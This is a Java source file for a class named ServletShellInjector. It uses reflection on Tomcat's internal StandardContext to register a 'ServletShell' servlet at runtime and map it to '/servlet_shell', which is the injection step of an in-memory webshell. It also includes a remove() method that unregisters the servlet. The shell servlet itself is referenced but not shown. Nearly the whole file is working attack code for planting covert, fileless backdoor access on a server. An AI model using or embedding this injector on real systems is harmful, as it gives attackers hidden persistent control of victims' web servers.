package org.sample.servlet;

import org.sample.utils.Reflections;

import javax.servlet.Servlet;
import java.util.Map;

public class ServletShellInjector {

    private final Object standardContext;
    private final String servletName;
    private final String urlPattern;

    public ServletShellInjector(Object standardContext) {
        this(standardContext, "ShellServlet", "/servlet_shell");
    }

    public ServletShellInjector(Object standardContext, String servletName, String urlPattern) {
        this.standardContext = standardContext;
        this.servletName = servletName;
        this.urlPattern = urlPattern;
    }

    @SuppressWarnings("unchecked")
    public boolean inject() throws Exception {
        Map<String, Object> children = (Map<String, Object>)
                Reflections.getField(standardContext, "children");
        if (children == null) {
            children = new java.util.HashMap<>();
            Reflections.setField(standardContext, "children", children);
        }
        if (children.containsKey(servletName)) {
            return false;
        }

        Class<?> wrapperClass = Class.forName("org.apache.catalina.core.StandardWrapper");
        Object wrapper = wrapperClass.newInstance();

        Reflections.invokeMethod(wrapper, "setName",
                new Class<?>[]{String.class}, servletName);
        Reflections.invokeMethod(wrapper, "setServletClass",
                new Class<?>[]{String.class}, ServletShell.class.getName());
        Reflections.invokeMethod(wrapper, "setLoadOnStartup",
                new Class<?>[]{int.class}, 1);

        Servlet shellInstance = new ServletShell();
        Reflections.invokeMethod(wrapper, "setServlet",
                new Class<?>[]{Servlet.class}, shellInstance);

        Reflections.invokeMethod(standardContext, "addChild",
                new Class<?>[]{Class.forName("org.apache.catalina.Container")}, wrapper);

        try {
            Reflections.invokeMethod(standardContext, "addServletMappingDecoded",
                    new Class<?>[]{String.class, String.class},
                    urlPattern, servletName);
        } catch (NoSuchMethodException e) {
            Reflections.invokeMethod(standardContext, "addServletMapping",
                    new Class<?>[]{String.class, String.class},
                    urlPattern, servletName);
        }

        return true;
    }

    @SuppressWarnings("unchecked")
    public void remove() throws Exception {
        Map<String, Object> children = (Map<String, Object>)
                Reflections.getField(standardContext, "children");
        if (children != null) {
            children.remove(servletName);
        }

        try {
            Reflections.invokeMethod(standardContext, "removeServletMapping",
                    new Class<?>[]{String.class}, urlPattern);
        } catch (Exception ignored) {}
    }
}
